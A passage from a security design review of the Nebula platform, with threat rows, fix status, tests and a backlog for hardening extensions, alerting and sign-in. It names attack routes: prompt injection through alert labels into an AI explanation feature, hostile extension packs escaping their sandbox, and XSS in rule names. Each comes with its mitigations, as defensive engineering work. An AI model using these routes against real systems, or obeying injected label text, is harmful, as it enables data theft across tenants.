| S-112 | medium | State, history and labels leak data to readers without data rights (label values hold identifiers), or across tenants | values and label values in a sibling table readable only with live `query`, masked otherwise, `Filter` on every list, tenant from credential, identical unknown and foreign answers (ALERTING 5, 10) | ALR-S5, ALR-S7 |
| S-113 | medium | Rule queries exhaust the datasource or the query engine (cardinality, cost, a rule storm); a flapping error floods the system | read only statements, group time budget, rows and series caps (error not truncation), tenant evaluation budget, auto pause after repeated errors with one notice (ALERTING 3.3) | ALR-S6 |
| S-114 | major (when built) | AI explanation: prompt injection through labels and series text, data to a third party model, model output in notifications or driving actions | only through the X33 gateway, evidence as untrusted `AiData`, class ceiling and redaction profile, on request of a person only, never in notification text, never changes state or calls write tools, off by default (ALERTING 8.4) | ALR-S9 |
| S-115 | medium | A detector extension exfiltrates series data or returns crafted scores; the baseline is poisoned by a slow ramp | detectors are pure compute (numbers only, no network, clock, storage or labels), WASM profile `pure` with fuel and memory caps, step limit of 10 percent a day, reset audited, optional static condition beside the anomaly rule (ALERTING 8.1, 8.3) | ALR-S10 |
| S-116 | medium | A dead or failing notification path is silent; at least once delivery duplicates or a crash loses a critical alert | durable queue, effect key dedupe, retries and dead letter, channel health and Home banner, fallback receiver, system class notice for a critical alert that could not be delivered (NOTIFICATIONS 12, 13) | NTF-S7, CH-N |
| S-117 | medium | Links in messages act as bearer capabilities (acknowledge or silence by URL), are guessable or replayed, or open redirect through data | links are built from ids on the tenant origin and open an authenticated page, GET changes nothing, no token in a URL, no inbound endpoint in v1 (NOTIFICATIONS 6, 8) | NTF-S3 variant, httpapi test |
| S-118 | minor | The test notification or channel create used to spam arbitrary recipients or probe internal hosts | `use` required, fixed test template with no data, fixed recipient set, 5 per hour per person, host is the approved one only, status class only (NOTIFICATIONS 13) | NTF-S10 |
| S-119 | medium | A channel extension (especially WASM) sees every message and the recipients, or impersonates another channel type | declarative adapters only in v1 (core does the transport), install dialog lists hosts and data classes, WASM later with credential injection by host and the AI providers' approval, channel type ids unique and `nebula.` reserved (NOTIFICATIONS 3) | conformNotify |
| S-120 | minor | Alert and rule names, labels and annotations render as markup or links in the UI, Home, search and the agent panel (stored XSS, UI deception) | plain text length limited names, labels validated by the registry, escaping in every view and in agent tool results, no URL scheme text in names (ALERTING 2) | ALR-U, UI test |

### What was checked and holds (designs of section 7g)

Alerting adds no execution path of its own: every evaluation is a scheduler trigger with a live authority check and an engine decision as the run principal; silences never change what evaluation concludes; the notification content is cut from the author's rights before it is redacted and escaped; the system class does not depend on the scheduler, the alerting extension or a routing policy; channels are tenant data with state, hash and review, so a changed destination stops sending until approved; no inbound endpoint is added; all rate and size limits are config keys read live and tightened by level.

## 7h. The sign-in lock is per name, and why (R158-03, p67a)

Five wrong passwords for a sign-in name lock that name for 15 minutes, whoever sends them. Known and unknown names lock the same way and answer the same (no oracle). The trade-off, decided: the lock stays **per name and not per (name, address) pair**.

- **Per name** is what stops password guessing. A guesser who spreads tries over many addresses (a botnet, a rotating proxy) still gets five tries per 15 minutes for the name, in total.
- **Per (name, address) pair** would let every new address try five more passwords, so a distributed guesser would try as many as it has addresses. It would stop the cheap lock-out of a sole administrator, and it would give the guesser the budget the lock exists to deny. Not done.
- The cost is real: anyone who can send five requests can keep a name out for 15 minutes, again and again. It is a denial of service of one person, not a disclosure. The per-address limiter (`IPLimit`, tries per minute per address) is separate and runs first: one address cannot use up the name's tries faster than the limit.
- The way back in, so a sole administrator is never shut out for good: (a) `nebula auth unlock <username>` on the server host (data directory, no session, audit row `access.user.unlock` by actor `cli`, written before the lock is cleared, nothing printed but the outcome); (b) `POST /v1/auth/users/{id}/unlock` for an administrator session: step-up with the administrator's own password, the hold rule, audited first, `dryRun`, `Idempotency-Key`, never an API token or a service identity; (c) the sign-in page says the lock lasts 15 minutes and what to do next (ask an administrator; the only administrator runs the command). `PATCH /v1/auth/users/{id}` with `unlock: true` answers 422 and points at the route (p68a): it cleared a lock with a session alone, so a stolen administrator session could clear another person's lock and keep guessing.
- Test: `core/server/auth/unlock_test.go` (`TestPerAddressLimiterAndPerNameLockWorkTogether`: addresses do not share the limiter, the name lock holds for every address including the right password, a fresh address does not get a fresh budget).

## 8. Fix order

1. **Now (days)**: S-001 (asset serving: auth, tenant check, headers, type allowlist), S-003 (storage ownership server side), S-009 id clash on every path and owner order, S-005 items 2 and 3 (sticky revocations, mandatory index signature outside `file:`), S-015, S-019. These are core-only changes with no author work except where `.html` or `.svg` files exist. Block ADR 0002 implementation lanes that mount third-party packs in the shell realm (X28.4 and later) until S-008 is in the design (done in this change) and the iframe runtime (X30.2) exists: first-party packs only until then.
2. **Next (weeks)**: S-002 (frame runtime and bridge, extension-bound tokens, step-up), S-007 (integrity), S-004 (signer pinning and namespaces), S-006, S-005 (rest), S-010, S-012, S-013.
3. **Then**: minors; the second review pass of the parts not covered (X30.20).

Because S-002 changes the extension runtime, it is a **major version bump of the extension contract** (`engines.ui` and a new `engines.runtime`): authors rebuild once. The release note and the advisory say so; versions built for the old runtime are listed as `legacy` for the deadline in the advisory, then revoked.

## 8a. Fix status (X32 "now" lane, commit `05ab574`)

What is fixed is stated per hole with the test that proves it. "Guard rail" means the check exists and is tested but does not stop hostile code in the shell realm; the real barrier is named.

| Hole | State | What changed | Proof (fails on the old code) |
|---|---|---|---|
| S-001 | **fixed** (`Content-Disposition: attachment` is unnecessary: nothing outside the allowlist is served) | `/ext/` needs an authenticated principal (session cookie, bearer, or in token mode the `nebula_ext_token` cookie scoped to `/ext/`), the content must be the tenant's own installed revision (`Catalog.ContentFor`, `extensions.AssetVisible`: installed at that version and not `blocked`, so a pending install is not served), every response carries `Content-Security-Policy: sandbox; default-src 'none'; frame-ancestors 'none'`, `nosniff`, `Cross-Origin-Resource-Policy: same-origin`, `Cache-Control: private, no-cache` and `Vary: Cookie, Authorization`; only `.js .mjs .css .json .map .png .jpg .webp .gif .woff2 .wasm .txt` are served, with a Content-Type from the table (never sniffed), a symlink cannot rename a script into a document; `pkg.Read` and `pkg.Pack` refuse `.html .htm .xhtml .shtml .svg .svgz .xml .xsl .xslt .pdf .mht` and unknown types under `web/` (case-insensitive) with an error naming the file; anonymous, other tenant, other revision, pending install: the same 404 | `core/server/httpapi/extasset_security_test.go`, `core/server/extstore/extstore_test.go` (`TestRegistryInstallsAreHotLoadedPerTenant` asset checks), `upload_test.go` (html, svg, xml, pdf, unknown type refused), `core/server/pkg/pkg_test.go` `TestWebTreeRefusesDocumentsAndUnknownTypes`; browser path: `tests/e2e/shell.test.mjs` (extensions still load in token mode) |
| S-001 follow-ups R43-06, R43-08 | **fixed** | Authenticated `/ext/` responses are `private, no-cache`, never immutable or public. Requests labelled `Sec-Fetch-Dest: worker, sharedworker, serviceworker, *worklet` get 404, `Service-Worker-Allowed` is never sent, and the shell CSP is `worker-src blob:` (no script under `/ext/` or the shell can become a worker; host made blob workers for ADR 0002 stay possible) | `TestExtAssetsPrivateAndNeverWorkers` |
| S-002 (2026-12-28, X32.2 first slice) | **partial: fixed for third-party visualization packs, open for every other extension kind** | Packs that are not first-party run in a sandboxed frame (opaque origin, own strict CSP with the runtime pinned by hash, `connect-src 'none'`, no workers, no nested frames, parent `frame-src` limited to `/_sbx/frame/`), talk to the shell only over a validated `MessageChannel` bridge, never hold a token or cookie; storage goes through the shell with an extension-bound token. First-party code and every extension that is not a visualization pack still run in the realm with the full session; step-up (X32.3), the permission to operation map and `web.integrity` are not built. Advisory NEBULA-SA-2026-0007 stays `active` | `tests/ui/viz-sandbox.spec.mjs` (hostile pack: cookies, storage, fetch, XHR, WebSocket, WebRTC, workers, eval, imports, parent, top, popups, forms, images, links, nested frames, postMessage spoofing, self navigation), `core/server/sbx` tests, `tests/unit/sbx-bridge.test.mjs` (fuzz) |
| S-003 (2026-12-28) | **fixed for sandboxed extensions, guard rail only for in-realm code** | The caller extension of a sandboxed pack comes from the server verified token; a forged `X-Nebula-Ext` is refused (`ext_claim_mismatch`), a token edited to name another extension fails its signature, tenant scope writes need a role the token never has. In-realm code still names itself by header (the S-003 row below) | `TestExtensionBoundTokenIsTheOnlySourceOfTheCallerExtension`, `TestForgedTokensAreRejected` |
| S-034 (2026-12-28) | **fixed for sandboxed extensions** (same mechanism), open for in-realm code | as S-003 | `TestExtensionBoundTokenReachesOnlyMarkedOperations` |
| S-008 (2026-12-28) | **fixed for third-party packs** (frame runtime; first-party packs stay in-realm by design until they move) | the interim block of R44-01 is replaced by the sandbox path: with `viz.sandbox` on third-party packs run in the frame, with it off they are blocked again; the loader never returns an in-realm implementation for a frame type | `tests/ui/viz-sandbox.spec.mjs`, `tests/unit/viz-loader.test.mjs` |
| S-003 | **partial: guard rail, NOT fixed** | The SDK names the calling extension (`X-Nebula-Ext`, forced in `send`). The server (`core/server/extkv`) refuses a caller that is not installed and approved for the tenant, refuses writes and deletes across extensions, allows a cross read only with `kv:read:<id>` in the caller's granted permissions and only for keys the owner marked `shared:true` (PUT body `shared`; default private; rows older than the column stay private except a closed transitional table for the keys `nebula.search` has always read), audits every cross read and refusal (`extstorage.cross_read`), and refuses direct session calls to a non-core namespace unless the principal is an admin. **Why it is not fixed:** every in-realm extension sends the same session cookie, so the caller claim is made by the code being constrained. A hostile extension can send another extension's id, or omit the header and read the core namespace. The real enforcement is the extension-bound capability token of S-002 (X32.2) | `core/server/extkv/ownership_test.go`; the forged-id test `TestForgedExtensionClaimIsRefusedPendingTokens` is **skipped on purpose** and points at X32.2 |
| S-005 item 2 (sticky) | **fixed** | A refresh only adds or replaces revocations. A registry that stops listing one does not lift it; only an authorized entry with `withdrawn: true` does. The digest of every installed revoked version is kept (`revoked_digests`), so the same bytes stay refused under another version string or registry. Survives restart | `TestRevocationsAreStickyAndSurviveReinstallAndRestart` |
| S-005 item 3 (signed index) | **fixed** | A registry that is not a local directory and has no operator index keys refuses to serve (`registry.ErrUnsignedIndex`). Explicit opt-in per registry `allowUnsignedIndex` (operator sources only, tenant registries cannot) or `registry.allow_unsigned_index` for `--registry` sources, logged as a warning at start. A `--registry` http(s) source without keys fails at start with the fix in the message | `TestNetworkRegistryWithoutIndexKeysIsRefused`; the s3 and tenant registry tests now sign their index |
| S-005 authority (R43-02) | **fixed** (X45.0a also: an unsigned withdrawal cannot lift a signed revocation) | A revocation is honoured only if (1) first-party id (`nebula.`): signed with the first-party key compiled into core (`firstPartyPublicKeys`, empty in a source build, so no index can revoke a first-party id there; operators block per tenant instead), never by a registry grant, advisory key or pin; (2) signed by the operator advisory key (`registry.advisory_key_file`); (3) signed by the key that signed the installed version of that id (the publisher revokes only its own work); (4) unsigned and inside an id prefix the operator granted that source (`revokeNamespaces` in the source settings, `registry.revoke_namespaces` for `--registry` sources). `nebula.` can never be granted. Everything else is ignored, reported in `RefreshResult.rejected` and audited as `store.revocation.rejected` | `TestRevocationAuthority` (13 cases), `TestRegistryCannotRevokeFirstPartyOrForeignIds` |
| S-004 (first part, X45.0b) | **partly fixed** | Per-id signer pin, rotation statements, admin `acceptSigner`, audit; open: key scopes by id pattern and namespaces (X45.0d) | `signerpin_test.go` |
| S-005 rest | **open** | ranges, `minSafeVersion`, key revocation, kill switch event, advisory feed (X32.6 item 1 and the rest of X30.6) | |
| S-009 | **fixed for what the review listed** | `CheckInstall` runs on service install, store install, upload, stage, approve, rollback **and now on dependency installs** (both the local and the store path), which also refuse revoked versions; the local installer refused no revoked version before. `viz.List` is the backstop: a revoked, blocked or ungranted pack is listed but never owns an id or alias and never outranks a working pack (before, a revoked pack that sorted first kept the id). Owner order is verified, then earlier installed, then id. **Not done:** namespace ownership for first-party ids and signer binding (that is S-004) | `TestRevokedPackNeverOwnsAnId`, `TestLocalInstallRunsTheGateAndTheChecks` |
| S-015 | **fixed** | One factory, `core/schemasafe.NewCompiler()`, denies every external resource and never quotes a path; all compilers use it (manifest, point and viz schemas, connector schemas, extension datasource types, source settings, migration config, API validation). A test fails if `jsonschema.NewCompiler(` appears anywhere else | `core/schemasafe` tests, `core/migrate/spec_schema_test.go`, `core/server/datasource/exttypes_schema_test.go` |
| S-019 | **fixed** | `extstore.OpenWithState` refuses `DefaultAllowUnsigned` without `Dev`, with a message that names `--dev` and `extensions.allow_unsigned` (the documented explicit override, an operator ceiling that tenants still opt into) | `TestProductionRefusesDevDefaults` |

Former gap, closed: `nebula.viz-basic`, `nebula.viz-text`, `nebula.viz-controls` (0.1.1) and the `nebula ext new --kind viz` scaffold now ship `preview.png` (240x160) instead of `preview.svg`; the manifest `preview` points at the png.

## 9. Proposed backlog items

For the coordinator to add under a new heading "X30 Security hardening from the first design review (docs/SECURITY-DESIGN-REVIEW.md)". Order is the fix order above. "Redo" lists who must act.

| Id | Sev | Item | Fix summary | Redo |
|---|---|---|---|---|
| X30.1 | blocker | S-001 extension asset serving | Authenticate and tenant-check `/ext/`, `sandbox` CSP and `nosniff` and `CORP` on every response, type allowlist, refuse html/svg/xml at install and serve, never sniff; e2e from section 7 | Authors with html/svg files: rebuild, bump, re-sign; found in a registry: revoke |
| X30.2 | blocker | S-002 sandboxed runtime and bridge | Separate-site sandbox host (`sbx` origin), frame loader, `MessageChannel` bridge, permission to operationId map in the spec, extension-bound capability tokens, audit `via`, first-party list, legacy compatibility mode with deadline; `engines.runtime` | All third-party extensions: rebuild, bump, re-sign; legacy versions revoked after deadline |
| X30.3 | blocker | S-002 step-up | WebAuthn (and password fallback in a shell dialog) step-up bound to the operation digest for the sensitive operation list; `x-nebula-step-up: true` in the spec; tests | none (core); API clients must supply step-up for these operations |
| X30.4 | major | S-003 storage ownership | Server enforces `extId` against token or `kv:read:<id>`; `shared` keys; audit cross-reads; e2e | Extensions reading others' storage: declare permission, bump; rotate secrets stored in tenant scope |
| X30.5 | major | S-004 signer pinning and namespaces | Pin (id, key), `rotatesTo` statements, `signer_changed` refusal, namespaces in index, key scoping to id patterns, first-party prefixes | Publishers: declare namespace; id squatters: rename and be revoked |
| X30.6 | major | S-005 revocation model | Ranges, key revocation, `minSafeVersion`, sticky state, signed index mandatory, `revocation.changed` kill switch event and shell unload, advisory feed (`docs/SECURITY-POLICY.md`), `nebula ext advisories`, admin screen | Operators set index keys; registries sign; named authors fix |
| X30.7 | major | S-006 shell realm and secrets | Freeze platform prototypes, captured copies, secrets display and step-up outside the document, no `sessionStorage` bearer in production | Polyfill authors: remove |
| X30.8 | major | S-007 integrity | `web.integrity` in manifest and archive signature, import map `integrity`, `nebula ext verify`, periodic directory verify | All extensions: rebuild, bump, re-sign |
| X30.9 | major | S-008 viz isolation (ADR 0002 section 15) | Frame runtime for packs, remove `impl`, frozen wrappers, register only owned ids, fail closed until frames exist | Viz packs: bridge build, bump, re-sign |
| X30.10 | major | S-009 one install check | `CheckInstall` on all paths and as `viz.List` backstop, first-party and namespace ownership, revoked never owns, alias rule, Go validator for ids, lengths and paths | Clashing packs: rename |
| X30.11 | medium | S-010 CSP and Trusted Types | Nonce import map, no inline style, Trusted Types policy, Permissions-Policy, CORP, DNS prefetch off; CSP test in e2e | Authors with inline styles or handlers: rebuild |
| X30.12 | medium | S-011 attribution of extension text | Quoted attributed notices, no extension text in shell dialog chrome, panel provenance badge | none |
| X30.13 | medium | S-012 agent surface | Ignore extension `safe`, scope ceiling for agent runs, approvals for tenant-wide writes, guarded dialer for MCP/OIDC/registry fetches, text wrapping and caps | Extensions with `safe` actions: re-declare, bump |
| X30.14 | medium | S-013 OAuth registration | Expiry of unused clients, per-range caps, consent shows redirect host and unverified label, refuse browser-origin registration, audit | none |
| X30.15 | minor | S-015 schema loader deny-all | `UseLoader` deny, `nebula://` only | none |
| X30.16 | minor | S-017 package structure rules | `pkg.Read` refuses symlinks, odd paths, duplicates, files outside allowed roots | Authors rebuild if rejected |
| X30.17 | minor | S-018 audit failure and transactional updates | Fail sensitive ops on audit failure, transactional viz settings | none |
| X30.18 | minor | S-019 production refuses dev defaults | Startup check | none |
| X30.19 | medium | Sandbox e2e suite | Egress canaries (HTTP, DNS, WebRTC, navigation), flood and heartbeat, clickjacking, flags test (`allow-same-origin` absent), hash mismatch, per ADR 0002 section 15 | none |
| X30.20 | medium | Second review pass | WASM limits, vault, OIDC, connectors, Explorer/Trace/Dashboards, supply chain, deploy | none |


#### H-9 (found by the security scanner, rule JS-ROOT-CLIMB): pack handed an open root inside Dashboards' closed root. Status: PARTLY FIXED (commit "Fix H-9: closed per-instance roots for visualization packs")

Fixed: `VizHost` creates a closed root per instance; a pack can no longer read sibling panels' drawn data (regression `tests/ui/viz-isolation.spec.mjs`, fails on the old code, reproduced). Agent panel components also get closed roots. Open: a same-realm pack can still climb to Dashboards' chrome through `root.host.getRootNode()`; this is not closable without the sandboxed frame (ADR 0002 15.13, X30.2). Until then: first-party signed packs only in-realm; third-party packs stay blocked from rendering in the shell realm.
